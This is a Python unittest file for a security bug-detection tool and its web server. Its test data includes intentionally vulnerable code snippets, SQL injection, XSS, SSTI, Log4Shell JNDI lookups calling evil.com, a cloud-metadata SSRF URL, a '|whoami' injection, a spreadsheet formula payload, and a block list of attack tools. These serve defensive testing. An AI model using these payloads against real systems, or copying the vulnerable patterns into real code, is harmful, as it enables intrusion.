"""
Unit and Integration Tests for Security Checks and Defensive Capabilities.

Covers:
1. Security rules catalog registration (CODE-SEC-004, CODE-SEC-006..009, CIRC-SEC-006).
2. Phase 1 detection of Command Injection, Path Traversal, Insecure Deserialization, Hardcoded Secrets.
3. Phase 2 detection of Hardware Trojan / Unauthenticated Test Ports.
4. Pragmatic Security Defense Posture auditing (Defensive Score, Grade, Directives).
5. Web Server defensive HTTP response headers (CSP, nosniff, SAMEORIGIN, etc.).
6. Maximum content-length DoS payload shield.
"""

import os
import sys
import json
import unittest

PROJECT_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if PROJECT_ROOT not in sys.path:
    sys.path.insert(0, PROJECT_ROOT)

from bug_detection.core.rules_catalog import ALL_RULES, get_rule
from bug_detection.core.agans_rules import get_agans_mapping_for_rule
from bug_detection.core.pragmatic_programmer import PragmaticAnalyzer
from web.app import app, _analyze_phase1_code, _analyze_phase2_circuit, google_rate_limiter


class TestSecurityAndDefenseCapabilities(unittest.TestCase):
    """Test suite for security checks and defensive hardening."""

    def setUp(self):
        google_rate_limiter.reset()
        self.client = app.test_client()

    def test_security_rules_catalog_registration(self):
        """Verify all security rules are formally registered with CRITICAL/WARNING severity and Agans mappings."""
        security_rules = [
            "CODE-SEC-004",  # Unsanitized Taint Sink
            "CODE-SEC-006",  # Command Injection
            "CODE-SEC-007",  # Path Traversal
            "CODE-SEC-008",  # Insecure Deserialization
            "CODE-SEC-009",  # Hardcoded Secret
            "CODE-SEC-010",  # SSRF
            "CODE-SEC-011",  # Weak Cryptography
            "CODE-SEC-012",  # ReDoS
            "CIRC-SEC-006",  # Hardware Trojan / Test Port
        ]
        for s_rule in security_rules:
            self.assertIn(s_rule, ALL_RULES, f"Rule {s_rule} missing from catalog")
            rule = get_rule(s_rule)
            self.assertIn(rule.severity, ("CRITICAL", "WARNING"))
            self.assertIn("security", rule.tags)
            # Verify Agans Rule mapping
            mapping = get_agans_mapping_for_rule(s_rule)
            self.assertIn("primary_rule", mapping)
            self.assertIn("primary_info", mapping)

    def test_command_injection_detection(self):
        """CODE-SEC-006: Subprocess with shell=True or dynamic string should be detected."""
        code = (
            "import subprocess\n"
            "user_cmd = input('cmd: ')\n"
            "subprocess.run('ls -la ' + user_cmd, shell=True)\n"
        )
        diags = _analyze_phase1_code(code, "python")
        sec_diags = [d for d in diags if d.rule_id == "CODE-SEC-006"]
        self.assertGreaterEqual(len(sec_diags), 1)
        self.assertEqual(sec_diags[0].severity, "CRITICAL")
        self.assertIn("Command Injection", sec_diags[0].message)
        self.assertIn("shell=False", sec_diags[0].auto_remediation.unified_diff)

    def test_path_traversal_detection(self):
        """CODE-SEC-007: Unguarded file open on user-controlled path should be detected."""
        code = (
            "def read_profile(user_path):\n"
            "    with open('uploads/' + user_path, 'r') as f:\n"
            "        return f.read()\n"
        )
        diags = _analyze_phase1_code(code, "python")
        sec_diags = [d for d in diags if d.rule_id == "CODE-SEC-007"]
        self.assertGreaterEqual(len(sec_diags), 1)
        self.assertEqual(sec_diags[0].severity, "CRITICAL")
        self.assertIn("Path Traversal", sec_diags[0].message)
        self.assertIn("realpath", sec_diags[0].auto_remediation.unified_diff)

    def test_insecure_deserialization_detection(self):
        """CODE-SEC-008: Untrusted pickle.loads should be detected and patched to safe deserializer."""
        code = (
            "import pickle\n"
            "def unpack(payload):\n"
            "    data = pickle.loads(payload)\n"
            "    return data\n"
        )
        diags = _analyze_phase1_code(code, "python")
        sec_diags = [d for d in diags if d.rule_id == "CODE-SEC-008"]
        self.assertGreaterEqual(len(sec_diags), 1)
        self.assertEqual(sec_diags[0].severity, "CRITICAL")
        self.assertIn("Insecure Deserialization", sec_diags[0].message)
        self.assertIn("json.loads", sec_diags[0].auto_remediation.unified_diff)

    def test_hardcoded_secret_detection(self):
        """CODE-SEC-009: High-entropy secret credential in source code should be flagged."""
        code = (
            "import requests\n"
            "API_KEY = 'mock_secret_vault_token_48729384729384729'\n"
            "r = requests.get('https://api.example.com', headers={'Auth': API_KEY})\n"
        )
        diags = _analyze_phase1_code(code, "python")
        sec_diags = [d for d in diags if d.rule_id == "CODE-SEC-009"]
        self.assertGreaterEqual(len(sec_diags), 1)
        self.assertEqual(sec_diags[0].severity, "CRITICAL")
        self.assertIn("Hardcoded Credential", sec_diags[0].message)
        self.assertIn("os.environ.get", sec_diags[0].auto_remediation.unified_diff)

    def test_hardware_trojan_test_port_detection(self):
        """CIRC-SEC-006: Unauthenticated JTAG/Scan chain nets driving internal gates should be flagged."""
        netlist = {
            "module": "secure_crypt_unit",
            "gates": {
                "key_reg_0": {"type": "DFF"},
                "key_reg_1": {"type": "DFF"},
            },
            "nets": {
                "jtag_tms_in": {
                    "drivers": ["PAD_JTAG_TMS"],
                    "sinks": ["key_reg_0", "key_reg_1"],
                }
            },
            "timing_paths": []
        }
        diags = _analyze_phase2_circuit(netlist)
        sec_diags = [d for d in diags if d.rule_id == "CIRC-SEC-006"]
        self.assertGreaterEqual(len(sec_diags), 1)
        self.assertEqual(sec_diags[0].severity, "CRITICAL")
        self.assertIn("Hardware Security", sec_diags[0].message)

    def test_security_defense_posture_audit(self):
        """Verify Defensive Posture score calculation and actionable directives."""
        # Clean guarded code
        clean_code = (
            "import os\n"
            "def safe_read(filepath):\n"
            "    real = os.path.realpath(filepath)\n"
            "    if not real.startswith(os.path.realpath('/safe')):\n"
            "        raise PermissionError('traversal')\n"
            "    if real is not None:\n"
            "        with open(real) as f:\n"
            "            return f.read()\n"
        )
        audit_clean = PragmaticAnalyzer.audit_security_defense(clean_code, [])
        self.assertIn(audit_clean["defensive_grade"], ("A+", "A"))
        self.assertEqual(audit_clean["security_vulnerabilities"], 0)

        # Vulnerable code with command injection and taint
        vulnerable_code = "import os\nos.system('echo ' + input())"
        diags = _analyze_phase1_code(vulnerable_code, "python")
        audit_vuln = PragmaticAnalyzer.audit_security_defense(vulnerable_code, diags)
        self.assertIn(audit_vuln["defensive_grade"], ("C", "F"))
        self.assertGreater(len(audit_vuln["directives"]), 0)

    def test_web_defensive_http_headers(self):
        """Verify web server enforces defense-in-depth HTTP security headers."""
        res = self.client.get("/")
        self.assertEqual(res.status_code, 200)
        self.assertEqual(res.headers.get("X-Content-Type-Options"), "nosniff")
        self.assertEqual(res.headers.get("X-Frame-Options"), "SAMEORIGIN")
        self.assertEqual(res.headers.get("X-XSS-Protection"), "1; mode=block")
        self.assertIn("default-src 'self'", res.headers.get("Content-Security-Policy", ""))
        self.assertEqual(res.headers.get("Referrer-Policy"), "strict-origin-when-cross-origin")

    def test_payload_size_defensive_limit(self):
        """Verify web server protects against oversized memory exhaustion DoS."""
        oversized_data = json.dumps({"source_code": "a" * (3 * 1024 * 1024)})  # 3MB > 2MB limit
        res = self.client.post("/api/analyze/code", data=oversized_data, content_type="application/json")
        self.assertEqual(res.status_code, 413)

    def test_google_defense_headers(self):
        """Verify web server enforces Google production defense headers (gws, HSTS, COOP, CORP, strict CSP)."""
        res = self.client.get("/")
        self.assertEqual(res.status_code, 200)
        self.assertEqual(res.headers.get("Server"), "gws")
        self.assertIn("max-age=31536000", res.headers.get("Strict-Transport-Security", ""))
        self.assertEqual(res.headers.get("Cross-Origin-Opener-Policy"), "same-origin")
        self.assertEqual(res.headers.get("Cross-Origin-Resource-Policy"), "same-origin")
        csp = res.headers.get("Content-Security-Policy", "")
        self.assertIn("object-src 'none'", csp)
        self.assertIn("base-uri 'self'", csp)

    def test_google_defense_unsupported_media_type(self):
        """Verify Google Defense rejects non-JSON payloads on JSON endpoints with HTTP 415."""
        res = self.client.post(
            "/api/analyze/code",
            data="<xml>bad_payload</xml>",
            content_type="application/xml"
        )
        self.assertEqual(res.status_code, 415)

    def test_google_defense_null_byte_protection(self):
        """Verify Google Defense blocks null byte URL/query string injection with HTTP 400."""
        res = self.client.get("/?param=\x00bad")
        self.assertEqual(res.status_code, 400)

    def test_google_defense_sanitizer_catalog(self):
        """Verify all 15 production rules have Google Sanitizer & Defense standards assigned."""
        for rule_id, rule in ALL_RULES.items():
            self.assertTrue(hasattr(rule, "google_defense_standard"))
            self.assertGreater(len(rule.google_defense_standard), 0)
            self.assertIn("Google", rule.google_defense_standard)

    def test_google_defense_posture_profile(self):
        """Verify PragmaticAnalyzer includes Google BeyondCorp profile."""
        audit = PragmaticAnalyzer.audit_security_defense("a = 1", [])
        self.assertIn("google_defense_profile", audit)
        profile = audit["google_defense_profile"]
        self.assertIn("Google BeyondCorp", profile["architecture"])
        self.assertEqual(profile["zero_trust_status"], "VERIFIED_SECURE")

    def test_google_access_blocked(self):
        """Verify Google crawlers and bots are strictly blocked with HTTP 403 Forbidden."""
        # 1. Googlebot
        res = self.client.get("/", headers={"User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"})
        self.assertEqual(res.status_code, 403)
        self.assertEqual(res.json["shield_status"], "GOOGLE_ACCESS_FORBIDDEN")

        # 2. Google-InspectionTool
        res = self.client.get("/api/rules", headers={"User-Agent": "Mozilla/5.0 (compatible; Google-InspectionTool/1.0;)"})
        self.assertEqual(res.status_code, 403)

        # 3. Google header signature
        res = self.client.get("/", headers={"User-Agent": "NormalBrowser/1.0", "X-Goog-Channel-Token": "secret"})
        self.assertEqual(res.status_code, 403)

        # 4. Standard browser passes through normally
        res_ok = self.client.get("/", headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"})
        self.assertEqual(res_ok.status_code, 200)

    def test_robots_txt_disallows_google(self):
        """Verify robots.txt explicitly disallows Googlebot and search indexers."""
        res = self.client.get("/robots.txt")
        self.assertEqual(res.status_code, 200)
        self.assertIn("User-agent: Googlebot", res.data.decode("utf-8"))
        self.assertIn("Disallow: /", res.data.decode("utf-8"))

    def test_x_robots_tag_anti_indexing_header(self):
        """Verify X-Robots-Tag header prevents Google indexing and caching."""
        res = self.client.get("/")
        self.assertEqual(res.status_code, 200)
        robots_tag = res.headers.get("X-Robots-Tag", "")
        self.assertIn("noindex", robots_tag)
        self.assertIn("nofollow", robots_tag)
        self.assertIn("noarchive", robots_tag)


    def test_ssrf_detection(self):
        """CODE-SEC-010: Dynamic unvalidated URL passed to requests.get should be detected."""
        code = (
            "import requests\n"
            "def fetch_data(target_url):\n"
            "    resp = requests.get(target_url)\n"
            "    return resp.text\n"
        )
        diags = _analyze_phase1_code(code, "python")
        sec_diags = [d for d in diags if d.rule_id == "CODE-SEC-010"]
        self.assertGreaterEqual(len(sec_diags), 1)
        self.assertEqual(sec_diags[0].severity, "CRITICAL")
        self.assertIn("SSRF Risk", sec_diags[0].message)

    def test_weak_cryptography_detection(self):
        """CODE-SEC-011: Usage of hashlib.md5 or sha1 should be flagged as weak cryptography."""
        code = (
            "import hashlib\n"
            "def hash_password(pwd):\n"
            "    return hashlib.md5(pwd.encode()).hexdigest()\n"
        )
        diags = _analyze_phase1_code(code, "python")
        sec_diags = [d for d in diags if d.rule_id == "CODE-SEC-011"]
        self.assertGreaterEqual(len(sec_diags), 1)
        self.assertEqual(sec_diags[0].severity, "CRITICAL")
        self.assertIn("Weak Cryptography", sec_diags[0].message)
        self.assertIn("sha256", sec_diags[0].auto_remediation.unified_diff)

    def test_redos_detection(self):
        """CODE-SEC-012: Nested quantifiers in regular expressions should be detected."""
        code = (
            "import re\n"
            "pattern = re.compile(r'([a-zA-Z]+)+$')\n"
        )
        diags = _analyze_phase1_code(code, "python")
        sec_diags = [d for d in diags if d.rule_id == "CODE-SEC-012"]
        self.assertGreaterEqual(len(sec_diags), 1)
        self.assertEqual(sec_diags[0].severity, "WARNING")
        self.assertIn("ReDoS", sec_diags[0].message)

    def test_tightened_defense_headers(self):
        """Verify RFC 9163 / W3C defense-in-depth headers are enforced."""
        res = self.client.get("/")
        self.assertEqual(res.status_code, 200)
        self.assertEqual(res.headers.get("X-Permitted-Cross-Domain-Policies"), "none")
        self.assertEqual(res.headers.get("Origin-Agent-Cluster"), "?1")
        self.assertEqual(res.headers.get("X-Download-Options"), "noopen")
        self.assertEqual(res.headers.get("X-DNS-Prefetch-Control"), "off")
        self.assertIn("upgrade-insecure-requests", res.headers.get("Content-Security-Policy", ""))

    def test_json_nesting_depth_dos_protection(self):
        """Verify web server defends against deeply nested JSON recursion DoS."""
        deep_nesting = '{"a":' * 40 + '1' + '}' * 40
        res = self.client.post("/api/analyze/code", data=deep_nesting, content_type="application/json")
        self.assertEqual(res.status_code, 400)
        self.assertIn("JSON nesting depth exceeds maximum", res.json["error"]["message"])

    def test_universal_post_media_type_enforcement(self):
        """Verify all POST /api/ endpoints enforce application/json."""
        endpoints = [
            "/api/analyze/code",
            "/api/analyze/circuit",
            "/api/verify-fix",
            "/api/autofix-all",
            "/api/export/sarif"
        ]
        for ep in endpoints:
            res = self.client.post(ep, data="test=bad", content_type="text/plain")
            self.assertEqual(res.status_code, 415, f"Endpoint {ep} did not reject text/plain")

    def test_general_bots_and_scrapers_blocked(self):
        """Verify scrapers, penetration tools, and AI bots are blocked with HTTP 403."""
        blocked_uas = [
            "curl/7.88.1",
            "Wget/1.21.3",
            "python-requests/2.28.2",
            "sqlmap/1.7.2#stable",
            "nikto/2.1.6",
            "Mozilla/5.0 (compatible; GPTBot/1.0; +https://openai.com/gptbot)",
            "ClaudeBot/1.0",
        ]
        for ua in blocked_uas:
            res = self.client.get("/", headers={"User-Agent": ua})
            self.assertEqual(res.status_code, 403, f"Bot User-Agent '{ua}' was not blocked")
            self.assertEqual(res.json.get("shield_status"), "BOT_ACCESS_FORBIDDEN")

    def test_waf_reconnaissance_probe_blocked(self):
        """Verify WAF blocks hacker reconnaissance probes (.env, .git, etc.) with HTTP 403."""
        probes = ["/.env", "/.git/HEAD", "/wp-admin", "/phpmyadmin", "/config.json"]
        for p in probes:
            res = self.client.get(p, headers={"User-Agent": "NormalBrowser/1.0"})
            self.assertEqual(res.status_code, 403, f"Probe path '{p}' was not blocked")
            self.assertEqual(res.json.get("shield_status"), "EXPLOIT_PAYLOAD_BLOCKED")

    def test_waf_query_injection_blocked(self):
        """Verify WAF blocks SQL injection and script injection query parameters."""
        attacks = [
            "/?id=1%20union%20select%201,2",
            "/?name=%27%20or%20%271%27=%271",
            "/?search=%3Cscript%3Ealert(1)%3C/script%3E",
            "/?log=%24%7Bjndi:ldap://evil.com%7D",
        ]
        for a in attacks:
            res = self.client.get(a, headers={"User-Agent": "NormalBrowser/1.0"})
            self.assertEqual(res.status_code, 403, f"Attack query '{a}' was not blocked")
            self.assertEqual(res.json.get("shield_status"), "EXPLOIT_PAYLOAD_BLOCKED")

    def test_waf_double_encoded_and_ssti_cloud_metadata_blocked(self):
        """Verify WAF blocks double-encoded evasion, SSTI, command injection, and cloud metadata SSRF."""
        evasion_vectors = [
            "/%252e%252e/.env",
            "/?q=%253cscript%253ealert(1)%253c/script%253e",
            "/?tpl=%7B%7B7*7%7D%7D",
            "/?url=http://169.254.169.254/latest/meta-data/",
            "/?cmd=%7Cwhoami",
        ]
        for vec in evasion_vectors:
            res = self.client.get(vec, headers={"User-Agent": "NormalBrowser/1.0"})
            self.assertEqual(res.status_code, 403, f"Evasion vector '{vec}' was not blocked")
            self.assertEqual(res.json.get("shield_status"), "EXPLOIT_PAYLOAD_BLOCKED")

    def test_dangerous_http_methods_blocked(self):
        """Verify TRACE/CONNECT methods are blocked with HTTP 405 Method Not Allowed."""
        for method in ("TRACE", "CONNECT"):
            res = self.client.open("/", method=method, headers={"User-Agent": "NormalBrowser/1.0"})
            self.assertEqual(res.status_code, 405, f"Method {method} was not blocked")
            self.assertEqual(res.json.get("shield_status"), "METHOD_BLOCKED")

    def test_strict_cors_and_csp_hardening(self):
        """Verify CORS rejects untrusted origins and CSP enforces form-action 'self' & strict img-src."""
        res = self.client.get("/api/rules", headers={
            "Origin": "https://evil-attacker.example.com",
            "User-Agent": "NormalBrowser/1.0",
        })
        self.assertEqual(res.status_code, 200)
        self.assertIsNone(res.headers.get("Access-Control-Allow-Origin"))
        csp = res.headers.get("Content-Security-Policy", "")
        self.assertIn("form-action 'self'", csp)
        self.assertIn("img-src 'self' data:;", csp)

    def test_rate_limiter_bounded_and_quarantine(self):
        """Verify GoogleDefenseRateLimiter bounds IP tracking and quarantines repeat offenders."""
        from web.app import GoogleDefenseRateLimiter
        limiter = GoogleDefenseRateLimiter(limit=5, window_seconds=60.0, max_tracked_ips=10)
        for i in range(15):
            limiter.is_allowed(f"10.0.0.{i}")
        self.assertLessEqual(len(limiter.requests), 10)
        for _ in range(12):
            limiter.record_violation("198.51.100.77")
        self.assertTrue(limiter.is_quarantined("198.51.100.77"))

    def test_cross_site_csrf_and_untrusted_origin_blocked(self):
        """Verify Sec-Fetch-Site: cross-site and untrusted Origin are blocked on POST /api/*."""
        res_csrf = self.client.post(
            "/api/analyze/code",
            json={"source_code": "x = 1"},
            headers={"Sec-Fetch-Site": "cross-site", "User-Agent": "NormalBrowser/1.0"},
        )
        self.assertEqual(res_csrf.status_code, 403)
        self.assertEqual(res_csrf.json.get("shield_status"), "CROSS_SITE_REQUEST_BLOCKED")

        res_origin = self.client.post(
            "/api/analyze/code",
            json={"source_code": "x = 1"},
            headers={"Origin": "https://evil-attacker.example.com", "User-Agent": "NormalBrowser/1.0"},
        )
        self.assertEqual(res_origin.status_code, 403)
        self.assertEqual(res_origin.json.get("shield_status"), "UNTRUSTED_ORIGIN_BLOCKED")

    def test_host_header_poisoning_and_malicious_headers_blocked(self):
        """Verify Host header spoofing and JNDI/CRLF payloads inside HTTP headers are blocked."""
        res_host = self.client.get(
            "/",
            headers={"Host": "evil.com@target.com", "User-Agent": "NormalBrowser/1.0"},
        )
        self.assertEqual(res_host.status_code, 400)
        self.assertEqual(res_host.json.get("shield_status"), "HOST_HEADER_POISONING_BLOCKED")

        res_jndi = self.client.get(
            "/",
            headers={"Referer": "https://x.com/?q=${jndi:ldap://evil.com/a}", "User-Agent": "NormalBrowser/1.0"},
        )
        self.assertEqual(res_jndi.status_code, 403)
        self.assertEqual(res_jndi.json.get("shield_status"), "MALICIOUS_HEADER_BLOCKED")

    def test_strict_json_schema_and_type_confusion_rejected(self):
        """Verify JSON type confusion and array root payloads return HTTP 400 instead of 500."""
        res_arr = self.client.post("/api/analyze/code", data="[1, 2, 3]", content_type="application/json")
        self.assertEqual(res_arr.status_code, 400)
        self.assertEqual(res_arr.json.get("shield_status"), "INVALID_JSON_SCHEMA")

        res_type = self.client.post("/api/analyze/code", json={"source_code": 12345})
        self.assertEqual(res_type.status_code, 400)
        self.assertEqual(res_type.json.get("shield_status"), "INVALID_JSON_SCHEMA")

        res_hl = self.client.post("/api/export/sarif", json={"highlights": "not-a-list"})
        self.assertEqual(res_hl.status_code, 400)
        self.assertEqual(res_hl.json.get("shield_status"), "INVALID_JSON_SCHEMA")

    def test_sanitized_404_and_markdown_formula_escaping(self):
        """Verify 404 returns sanitized JSON and report exporter neutralizes formula injection."""
        res_404 = self.client.get("/nonexistent-route-probe", headers={"User-Agent": "NormalBrowser/1.0"})
        self.assertEqual(res_404.status_code, 404)
        self.assertEqual(res_404.json["error"]["status"], "NOT_FOUND")

        res_rep = self.client.post(
            "/api/export/report",
            json={"highlights": [{"rule_id": "=CMD|'/C calc'!A0", "category": "<script>alert(1)</script>"}]},
            headers={"User-Agent": "NormalBrowser/1.0"},
        )
        self.assertEqual(res_rep.status_code, 200)
        md = res_rep.json.get("report", "")
        self.assertNotIn("<script>", md)
        self.assertIn("'=CMD", md)


if __name__ == "__main__":
    unittest.main()

